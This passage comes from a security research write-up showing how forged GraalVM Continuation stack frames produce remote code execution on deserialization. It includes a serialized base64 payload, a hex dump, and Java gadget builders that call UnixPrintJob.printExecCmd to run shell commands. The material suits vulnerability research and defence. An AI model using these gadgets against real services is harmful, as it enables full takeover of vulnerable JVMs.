        String data = "rO0ABXNyACpvcmcuZ3JhYWx2bS5jb250aW51YXRpb25zLkNvbnRpbnVhdGlvbkltcGyvC5T4iS1T4wMAA0wACmVudHJ5UG9pbnR0ADJMb3JnL2dyYWFsdm0vY29udGludWF0aW9ucy9Db250aW51YXRpb25FbnRyeVBvaW50O0wADnN0YWNrRnJhbWVIZWFkdAA4TG9yZy9ncmFhbHZtL2NvbnRpbnVhdGlvbnMvQ29udGludWF0aW9uSW1wbCRGcmFtZVJlY29yZDtMAAVzdGF0ZXQAMkxvcmcvZ3JhYWx2bS9jb250aW51YXRpb25zL0NvbnRpbnVhdGlvbkltcGwkU3RhdGU7eHIAJm9yZy5ncmFhbHZtLmNvbnRpbnVhdGlvbnMuQ29udGludWF0aW9uO0E7J0TPdTECAAB4cgAyb3JnLmdyYWFsdm0uY29udGludWF0aW9ucy5Db250aW51YXRpb25TZXJpYWxpemFibGWCvQlsCVXcRAIAAHhwdwEgfnIAMG9yZy5ncmFhbHZtLmNvbnRpbnVhdGlvbnMuQ29udGludWF0aW9uSW1wbCRTdGF0ZQAAAAAAAAAAEgAAeHIADmphdmEubGFuZy5FbnVtAAAAAAAAAAASAAB4cHQACVNVU1BFTkRFRHNyAAtleHBsb2l0LkpvYkrZKDkQkP/YAgAAeHB3CAGAAAADcnVudXIAE1tMamF2YS5sYW5nLk9iamVjdDuQzlifEHMpbAIAAHhwAAAACnBxAH4ABnNyACtvcmcuZ3JhYWx2bS5jb250aW51YXRpb25zLlN1c3BlbmRDYXBhYmlsaXR5Qnq2pZepZOUCAAFMAAxjb250aW51YXRpb250ACxMb3JnL2dyYWFsdm0vY29udGludWF0aW9ucy9Db250aW51YXRpb25JbXBsO3hxAH4ABXEAfgAGcHBwcHBwcHVyAAJbSnggBLUSsXWTAgAAeHAAAAAKAAAAAAAAACcAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAB3EVYAAAAAJgEBgAEABXN0YXJ0dXEAfgANAAAABXBxAH4ADHEAfgARcHB1cQB+ABIAAAAFAAAAAAAAAAoAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAHdjVgFMgAIAK29yZy5ncmFhbHZtLmNvbnRpbnVhdGlvbnMuU3VzcGVuZENhcGFiaWxpdHkAAAAJAQCAAwAlc3VuLnByaW50LlVuaXhQcmludEpvYiRQcmludGVyU3Bvb2xlcgAAdXEAfgANAAAAB3BwdAABYXQAAWJ0AAFjdAABZHQAAWV1cQB+ABIAAAAHAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAB3RkyABAAQamF2YS5sYW5nLk9iamVjdAAAAABiAQCABQAWc3VuLnByaW50LlVuaXhQcmludEpvYoAGAAxwcmludEV4ZWNDbWR1cQB+AA0AAAAPcHBxAH4AF3EAfgAYcQB+ABlxAH4AGnEAfgAbdAABZnQAAWd0AAFodAABaXQAAWp0AAFrdAABbHVyABNbTGphdmEubGFuZy5TdHJpbmc7rdJW5+kde0cCAAB4cAAAAAN0AAcvYmluL3NodAACLWN0ABJvcGVuIC1hIENhbGN1bGF0b3J1cQB+ABIAAAAPAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAd0pMgAcAE1tMamF2YS5sYW5nLlN0cmluZzsGTIAIABBqYXZhLmxhbmcuU3RyaW5nTAAIWkwACElMAAgAAAFvAQGACQAHc3VzcGVuZHVxAH4ADQAAAANwcQB+AAZwdXEAfgASAAAAAwAAAAAAAAACAAAAAAAAAAAAAAAAAAAAAHcHVgAAAAABAHg=";

        Continuation continuation = (Continuation) SerializeUtil.deserialize(Base64.getDecoder().decode(data));
        continuation.resume();
    }
}
```

Output:

```bash
Exception in thread "main" java.lang.ClassNotFoundException: exploit.Job
	at java.base/jdk.internal.loader.BuiltinClassLoader.loadClass(BuiltinClassLoader.java:641)
	at java.base/jdk.internal.loader.ClassLoaders$AppClassLoader.loadClass(ClassLoaders.java:188)
	at java.base/java.lang.ClassLoader.loadClass(ClassLoader.java:526)
	at java.base/java.lang.Class.forName0(Native Method)
	at java.base/java.lang.Class.forName(Class.java:534)
	at java.base/java.lang.Class.forName(Class.java:513)
	at java.base/java.io.ObjectInputStream.resolveClass(ObjectInputStream.java:804)
	at java.base/java.io.ObjectInputStream.readNonProxyDesc(ObjectInputStream.java:2061)
	at java.base/java.io.ObjectInputStream.readClassDesc(ObjectInputStream.java:1927)
	at java.base/java.io.ObjectInputStream.readOrdinaryObject(ObjectInputStream.java:2252)
	at java.base/java.io.ObjectInputStream.readObject0(ObjectInputStream.java:1762)
	at java.base/java.io.ObjectInputStream.readObject(ObjectInputStream.java:540)
	at java.base/java.io.ObjectInputStream.readObject(ObjectInputStream.java:498)
	at org.graalvm.continuations.ContinuationImpl.readObjectExternalImpl(ContinuationImpl.java:664)
	at org.graalvm.continuations.ContinuationImpl.readObject(ContinuationImpl.java:595)
	at java.base/jdk.internal.reflect.DirectMethodHandleAccessor.invoke(DirectMethodHandleAccessor.java:103)
	at java.base/java.lang.reflect.Method.invoke(Method.java:580)
	at java.base/java.io.ObjectStreamClass.invokeReadObject(ObjectStreamClass.java:1102)
	at java.base/java.io.ObjectInputStream.readSerialData(ObjectInputStream.java:2444)
	at java.base/java.io.ObjectInputStream.readOrdinaryObject(ObjectInputStream.java:2284)
	at java.base/java.io.ObjectInputStream.readObject0(ObjectInputStream.java:1762)
	at java.base/java.io.ObjectInputStream.readObject(ObjectInputStream.java:540)
	at java.base/java.io.ObjectInputStream.readObject(ObjectInputStream.java:498)
	at util.SerializeUtil.deserialize(SerializeUtil.java:20)
	at exploit.Test.main(Test.java:12)
```

Here’s the hex dump of the serialized payload:

```bash
00000000: aced 0005 7372 002a 6f72 672e 6772 6161  ....sr.*org.graa
00000010: 6c76 6d2e 636f 6e74 696e 7561 7469 6f6e  lvm.continuation
00000020: 732e 436f 6e74 696e 7561 7469 6f6e 496d  s.ContinuationIm
00000030: 706c af0b 94f8 892d 53e3 0300 034c 000a  pl.....-S....L..
00000040: 656e 7472 7950 6f69 6e74 7400 324c 6f72  entryPointt.2Lor
00000050: 672f 6772 6161 6c76 6d2f 636f 6e74 696e  g/graalvm/contin
00000060: 7561 7469 6f6e 732f 436f 6e74 696e 7561  uations/Continua
00000070: 7469 6f6e 456e 7472 7950 6f69 6e74 3b4c  tionEntryPoint;L
00000080: 000e 7374 6163 6b46 7261 6d65 4865 6164  ..stackFrameHead
00000090: 7400 384c 6f72 672f 6772 6161 6c76 6d2f  t.8Lorg/graalvm/
000000a0: 636f 6e74 696e 7561 7469 6f6e 732f 436f  continuations/Co
000000b0: 6e74 696e 7561 7469 6f6e 496d 706c 2446  ntinuationImpl$F
000000c0: 7261 6d65 5265 636f 7264 3b4c 0005 7374  rameRecord;L..st
000000d0: 6174 6574 0032 4c6f 7267 2f67 7261 616c  atet.2Lorg/graal
000000e0: 766d 2f63 6f6e 7469 6e75 6174 696f 6e73  vm/continuations
000000f0: 2f43 6f6e 7469 6e75 6174 696f 6e49 6d70  /ContinuationImp
00000100: 6c24 5374 6174 653b 7872 0026 6f72 672e  l$State;xr.&org.
00000110: 6772 6161 6c76 6d2e 636f 6e74 696e 7561  graalvm.continua
00000120: 7469 6f6e 732e 436f 6e74 696e 7561 7469  tions.Continuati
00000130: 6f6e 3b41 3b27 44cf 7531 0200 0078 7200  on;A;'D.u1...xr.
00000140: 326f 7267 2e67 7261 616c 766d 2e63 6f6e  2org.graalvm.con
00000150: 7469 6e75 6174 696f 6e73 2e43 6f6e 7469  tinuations.Conti
00000160: 6e75 6174 696f 6e53 6572 6961 6c69 7a61  nuationSerializa
00000170: 626c 6582 bd09 6c09 55dc 4402 0000 7870  ble...l.U.D...xp
00000180: 7701 207e 7200 306f 7267 2e67 7261 616c  w. ~r.0org.graal
00000190: 766d 2e63 6f6e 7469 6e75 6174 696f 6e73  vm.continuations
000001a0: 2e43 6f6e 7469 6e75 6174 696f 6e49 6d70  .ContinuationImp
000001b0: 6c24 5374 6174 6500 0000 0000 0000 0012  l$State.........
000001c0: 0000 7872 000e 6a61 7661 2e6c 616e 672e  ..xr..java.lang.
000001d0: 456e 756d 0000 0000 0000 0000 1200 0078  Enum...........x
000001e0: 7074 0009 5355 5350 454e 4445 4473 7200  pt..SUSPENDEDsr.
000001f0: 0b65 7870 6c6f 6974 2e4a 6f62 4ad9 2839  .exploit.JobJ.(9
00000200: 1090 ffd8 0200 0078 7077 0801 8000 0003  .......xpw......
00000210: 7275 6e75 7200 135b 4c6a 6176 612e 6c61  runur..[Ljava.la
00000220: 6e67 2e4f 626a 6563 743b 90ce 589f 1073  ng.Object;..X..s
00000230: 296c 0200 0078 7000 0000 0a70 7100 7e00  )l...xp....pq.~.
00000240: 0673 7200 2b6f 7267 2e67 7261 616c 766d  .sr.+org.graalvm
00000250: 2e63 6f6e 7469 6e75 6174 696f 6e73 2e53  .continuations.S
00000260: 7573 7065 6e64 4361 7061 6269 6c69 7479  uspendCapability
00000270: 427a b6a5 97a9 64e5 0200 014c 000c 636f  Bz....d....L..co
00000280: 6e74 696e 7561 7469 6f6e 7400 2c4c 6f72  ntinuationt.,Lor
00000290: 672f 6772 6161 6c76 6d2f 636f 6e74 696e  g/graalvm/contin
000002a0: 7561 7469 6f6e 732f 436f 6e74 696e 7561  uations/Continua
000002b0: 7469 6f6e 496d 706c 3b78 7100 7e00 0571  tionImpl;xq.~..q
000002c0: 007e 0006 7070 7070 7070 7075 7200 025b  .~..pppppppur..[
000002d0: 4a78 2004 b512 b175 9302 0000 7870 0000  Jx ....u....xp..
000002e0: 000a 0000 0000 0000 0027 0000 0000 0000  .........'......
000002f0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000300: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000310: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000320: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000330: 0000 7711 5600 0000 0026 0101 8001 0005  ..w.V....&......
00000340: 7374 6172 7475 7100 7e00 0d00 0000 0570  startuq.~......p
00000350: 7100 7e00 0c71 007e 0011 7070 7571 007e  q.~..q.~..ppuq.~
00000360: 0012 0000 0005 0000 0000 0000 000a 0000  ................
00000370: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000380: 0000 0000 0000 0000 0000 0000 0000 7763  ..............wc
00000390: 5601 4c80 0200 2b6f 7267 2e67 7261 616c  V.L...+org.graal
000003a0: 766d 2e63 6f6e 7469 6e75 6174 696f 6e73  vm.continuations
000003b0: 2e53 7573 7065 6e64 4361 7061 6269 6c69  .SuspendCapabili
000003c0: 7479 0000 0009 0100 8003 0025 7375 6e2e  ty.........%sun.
000003d0: 7072 696e 742e 556e 6978 5072 696e 744a  print.UnixPrintJ
000003e0: 6f62 2450 7269 6e74 6572 5370 6f6f 6c65  ob$PrinterSpoole
000003f0: 7200 0075 7100 7e00 0d00 0000 0770 7074  r..uq.~......ppt
00000400: 0001 6174 0001 6274 0001 6374 0001 6474  ..at..bt..ct..dt
00000410: 0001 6575 7100 7e00 1200 0000 0700 0000  ..euq.~.........
00000420: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000430: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000440: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000450: 0000 0000 0077 464c 8004 0010 6a61 7661  .....wFL....java
00000460: 2e6c 616e 672e 4f62 6a65 6374 0000 0000  .lang.Object....
00000470: 6201 0080 0500 1673 756e 2e70 7269 6e74  b......sun.print
00000480: 2e55 6e69 7850 7269 6e74 4a6f 6280 0600  .UnixPrintJob...
00000490: 0c70 7269 6e74 4578 6563 436d 6475 7100  .printExecCmduq.
000004a0: 7e00 0d00 0000 0f70 7071 007e 0017 7100  ~......ppq.~..q.
000004b0: 7e00 1871 007e 0019 7100 7e00 1a71 007e  ~..q.~..q.~..q.~
000004c0: 001b 7400 0166 7400 0167 7400 0168 7400  ..t..ft..gt..ht.
000004d0: 0169 7400 016a 7400 016b 7400 016c 7572  .it..jt..kt..lur
000004e0: 0013 5b4c 6a61 7661 2e6c 616e 672e 5374  ..[Ljava.lang.St
000004f0: 7269 6e67 3bad d256 e7e9 1d7b 4702 0000  ring;..V...{G...
00000500: 7870 0000 0003 7400 072f 6269 6e2f 7368  xp....t../bin/sh
00000510: 7400 022d 6374 0012 6f70 656e 202d 6120  t..-ct..open -a
00000520: 4361 6c63 756c 6174 6f72 7571 007e 0012  Calculatoruq.~..
00000530: 0000 000f 0000 0000 0000 0000 0000 0000  ................
00000540: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000550: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000560: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000570: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000580: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000590: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000005a0: 0000 0000 0000 0000 0000 0000 774a 4c80  ............wJL.
000005b0: 0700 135b 4c6a 6176 612e 6c61 6e67 2e53  ...[Ljava.lang.S
000005c0: 7472 696e 673b 064c 8008 0010 6a61 7661  tring;.L....java
000005d0: 2e6c 616e 672e 5374 7269 6e67 4c00 085a  .lang.StringL..Z
000005e0: 4c00 0849 4c00 0800 0001 6f01 0180 0900  L..IL.....o.....
000005f0: 0773 7573 7065 6e64 7571 007e 000d 0000  .suspenduq.~....
00000600: 0003 7071 007e 0006 7075 7100 7e00 1200  ..pq.~..puq.~...
00000610: 0000 0300 0000 0000 0000 0200 0000 0000  ................
00000620: 0000 0000 0000 0000 0000 0077 0756 0000  ...........w.V..
00000630: 0000 0100 78                             ....x
```

At position `000001f0`, you can see that the `Job` class still exists.

This is because, in `stackFrameHead`, we did not modify or delete the stack frame of the Job class

```bash
Continuation[SUSPENDED] with recorded frames:
  org.graalvm.continuations.ContinuationImpl.suspend(ContinuationImpl.java:821)
    Current bytecode index: 1
    Pointers: [this continuation, null]
    Primitives: 0, 0
  java.desktop/sun.print.UnixPrintJob.printExecCmd(UnixPrintJob.java:901)
    Current bytecode index: 367
    Pointers: [null, a, b, c, d, e, f, g, h, i, j, k, l, [Ljava.lang.String;@25af762a]
    Primitives: 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0
  java.desktop/sun.print.UnixPrintJob$PrinterSpooler.run(UnixPrintJob.java:983)
    Current bytecode index: 98
    Pointers: [null, a, b, c, d, e]
    Primitives: 0, 0, 0, 0, 0, 0
  app//exploit.Job.start(Job.java:12)
    Current bytecode index: 9
    Pointers: [exploit.Job@28f12a0f, org.graalvm.continuations.SuspendCapability@42a86b92, null, null]
    Primitives: 0, 0, 0, 0
  org.graalvm.continuations.ContinuationImpl.run(ContinuationImpl.java:697)
    Current bytecode index: 38
    Pointers: [this continuation, org.graalvm.continuations.SuspendCapability@42a86b92, null, null, null, null, null, null, null]
    Primitives: 0, 0, 0, 0, 0, 0, 0, 0, 0
```

In addition, the `entryPoint` field in the `Continuation` object will also have a reference to the instantiated `Job` object

![image-20250823131757730](./images/14.webp)

Therefore, the payload above is not completely a “JDK-Only Gadget”. The solution is to delete the stack frame of the `Job` class (see `[2]`) and set the value of `entryPoint` to null to clear the reference to the instantiated `Job` object (see `[1]`).

```java
package exploit.gadget;

import exploit.Job;
import util.ReflectUtil;
import util.SerializeUtil;
import org.graalvm.continuations.Continuation;

import java.lang.reflect.Method;

public class OnlyJdkGadget {
    public static void main(String[] args) throws Exception {
        Job job = new Job();

        Continuation continuation = Continuation.create(job);
        continuation.resume();

        byte[] serialized = SerializeUtil.serialize(continuation);
        System.out.println("serialized");

        Continuation deserialized = (Continuation) SerializeUtil.deserialize(serialized);
        System.out.println("deserialized");

        // [1]
        ReflectUtil.setFieldValue(deserialized, "entryPoint", null);

        // org.graalvm.continuations.ContinuationImpl.run
        Object stackFrameHead = ReflectUtil.getFieldValue(deserialized, "stackFrameHead");
        Object next = stackFrameHead;

        Method method;
        Object[] pointers;
        long[] primitives;
        int bci;

        // exploit.Job.start
        next = ReflectUtil.getFieldValue(next, "next");
        // org.graalvm.continuations.SuspendCapability.suspend
        next = ReflectUtil.getFieldValue(next, "next");

        method = Class.forName("sun.print.UnixPrintJob$PrinterSpooler").getDeclaredMethod("run");
        pointers = new Object[]{ null, null, "a", "b", "c", "d", "e", "f", "g", "h", "i", "j", "k", "l" };
        primitives = new long[]{  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0 };
        bci = 98;

        ReflectUtil.setFieldValue(next, "method", method);
        ReflectUtil.setFieldValue(next, "pointers", pointers);
        ReflectUtil.setFieldValue(next, "primitives", primitives);
        ReflectUtil.setFieldValue(next, "bci", bci);

        // [2]
        ReflectUtil.setFieldValue(deserialized, "stackFrameHead", next);

        // org.graalvm.continuations.ContinuationImpl.trySuspend
        next = ReflectUtil.getFieldValue(next, "next");

        String cmd = "open -a Calculator";

        method = Class.forName("sun.print.UnixPrintJob").getDeclaredMethod("printExecCmd", String.class, String.class, boolean.class, String.class, int.class, String.class);
        pointers = new Object[]{ null, null, "a", "b", "c", "d", "e", "f", "g", "h", "i", "j", "k", "l", new String[] { "/bin/bash", "-c", cmd } };
        primitives = new long[]{  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0 };
        bci = 367;

        ReflectUtil.setFieldValue(next, "method", method);
        ReflectUtil.setFieldValue(next, "pointers", pointers);
        ReflectUtil.setFieldValue(next, "primitives", primitives);
        ReflectUtil.setFieldValue(next, "bci", bci);

        System.out.println(deserialized.toDebugString());
        deserialized.resume();
    }
}
```

*It is worth noting that I choose to delete the two stack frames at the bottom here, because if you choose to delete only the stack frame of the `Job` class or other methods, the following exception may be thrown.*

```bash
Exception in thread "main" org.graalvm.continuations.IllegalMaterializedRecordException: Wrong method on the recorded frames
```

So, the modified stackFrameHead is as follows:

```bash
Continuation[SUSPENDED] with recorded frames:
  org.graalvm.continuations.ContinuationImpl.suspend(ContinuationImpl.java:821)
    Current bytecode index: 1
    Pointers: [this continuation, null]
    Primitives: 0, 0
  java.desktop/sun.print.UnixPrintJob.printExecCmd(UnixPrintJob.java:901)
    Current bytecode index: 367
    Pointers: [null, a, b, c, d, e, f, g, h, i, j, k, l, [Ljava.lang.String;@5b5f1655]
    Primitives: 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0
  java.desktop/sun.print.UnixPrintJob$PrinterSpooler.run(UnixPrintJob.java:983)
    Current bytecode index: 98
    Pointers: [null, a, b, c, d, e, f, g, h, i, j, k, l]
    Primitives: 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0
```

After executing the code in a clean environment, the command is successfully executed.

![image-20250823132903656](./images/15.webp)

At this point, this payload can be called a true “JDK-Only Gadget”.

### Constructing Gadget through Generator

Although `Generator` is a high-level usage of the Continuation API, it is essentially no different from `ContinuationEntryPoint`: the `emit` method is similar to the `suspend` method, and the `nextElement` method is similar to the `resume` method.

I won’t go into detail on how to construct a gadget based on the `Generator`, but it is possible. You can refer to the following payload:

```java
package exploit;

import org.graalvm.continuations.Generator;

public class Counter extends Generator<Integer> {
    private int count;

    public Counter() {
        count = 0;
    }

    @Override
    protected void generate() {
        while (true) {
            count ++;
            System.out.println("count: " + count);
            emit(count);
        }
    }
}
```

```java
package exploit.gadget;

import exploit.Counter;
import util.ReflectUtil;
import util.SerializeUtil;
import org.graalvm.continuations.Continuation;
import org.graalvm.continuations.Generator;

import java.lang.reflect.Method;

public class GeneratorGadget {
    public static void main(String[] args) throws Exception {
        Counter counter = new Counter();
        counter.nextElement();

        byte[] serialized = SerializeUtil.serialize(counter);
        System.out.println("serialized");

        Counter deserialized = (Counter) SerializeUtil.deserialize(serialized);
        System.out.println("deserialized");

        Continuation continuation = (Continuation) ReflectUtil.getFieldValue(Generator.class, deserialized, "continuation");

        // org.graalvm.continuations.ContinuationImpl.run
        Object stackFrameHead = ReflectUtil.getFieldValue(continuation, "stackFrameHead");
        Object next = stackFrameHead;

        Method method;
        Object[] pointers;
        long[] primitives;
        int bci;

        // org.graalvm.continuations.Generator$$Lambda/1382.start
        next = ReflectUtil.getFieldValue(next, "next");
        // org.graalvm.continuations.Generator.lambda$new$4fbf9434$1
        next = ReflectUtil.getFieldValue(next, "next");
        // exploit.Counter.generate
        next = ReflectUtil.getFieldValue(next, "next");
        // org.graalvm.continuations.Generator.emit
        next = ReflectUtil.getFieldValue(next, "next");
        // org.graalvm.continuations.SuspendCapability.suspend
        next = ReflectUtil.getFieldValue(next, "next");

        method = Class.forName("sun.print.UnixPrintJob$PrinterSpooler").getDeclaredMethod("run");
        pointers = new Object[]{ null, null, "a", "b" };
        primitives = new long[]{ 0, 0, 0, 0 };
        bci = 98;

        ReflectUtil.setFieldValue(next, "method", method);
        ReflectUtil.setFieldValue(next, "pointers", pointers);
        ReflectUtil.setFieldValue(next, "primitives", primitives);
        ReflectUtil.setFieldValue(next, "bci", bci);

        // org.graalvm.continuations.ContinuationImpl.trySuspend
        next = ReflectUtil.getFieldValue(next, "next");

        method = Class.forName("sun.print.UnixPrintJob").getDeclaredMethod("printExecCmd", String.class, String.class, boolean.class, String.class, int.class, String.class);
        pointers = new Object[]{ null, null, "a", "b", "c", "d", "e", "f", "g", "h", "i", "j", "k", "l", new String[] { "/bin/sh", "-c", "touch /tmp/pwned" } };
        primitives = new long[]{  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0 };
        bci = 367;

        ReflectUtil.setFieldValue(next, "method", method);
        ReflectUtil.setFieldValue(next, "pointers", pointers);
        ReflectUtil.setFieldValue(next, "primitives", primitives);
        ReflectUtil.setFieldValue(next, "bci", bci);

        System.out.println(continuation.toDebugString());

        ReflectUtil.setFieldValue(Generator.class, deserialized, "continuation", continuation);
        deserialized.nextElement();
    }
}
```

Note that the `UnixPrintJob` gadget constructed based on `Generator` cannot be a “JDK-Only Gadget”. This is because `Generator` is an abstract class and has no default implementation class. In contrast, although `Continuation` is also an abstract class, it has `ContinuationImpl` as the default implementation class.

This means that the serialized payload must contain a user-defined class that inherits from `Generator` (the `Counter` class described above). If this class is missing, deserialization will fail.

## Conclusion

The Continuation API of GraalVM Espresso JDK is undoubtedly a powerful feature, but it also brings many risks. Attackers can forge the `stackFrameHead` structure to execute malicious logic and cause remote code execution. This corresponds to the warning in the GitHub documentation:

> Deserializing a continuation supplied by an attacker will allow a complete takeover of the JVM. Only resume continuations you persist yourself!

In short, when the following code exists in the Java application, it is possible to achieve RCE through a specific gadget (even JDK-only).

```java
package exploit;

import org.graalvm.continuations.Continuation;
import util.SerializeUtil;

import java.util.Base64;

public class Test {
    public static void main(String[] args) throws Exception {
        String data = "......";

        Continuation continuation = (Continuation) SerializeUtil.deserialize(Base64.getDecoder().decode(data));
        continuation.resume();
    }
}
```

Although this article describes in detail the steps to construct an RCE gadget based on the `UnixPrintJob` class, there are certainly more RCE gadgets to be discovered.
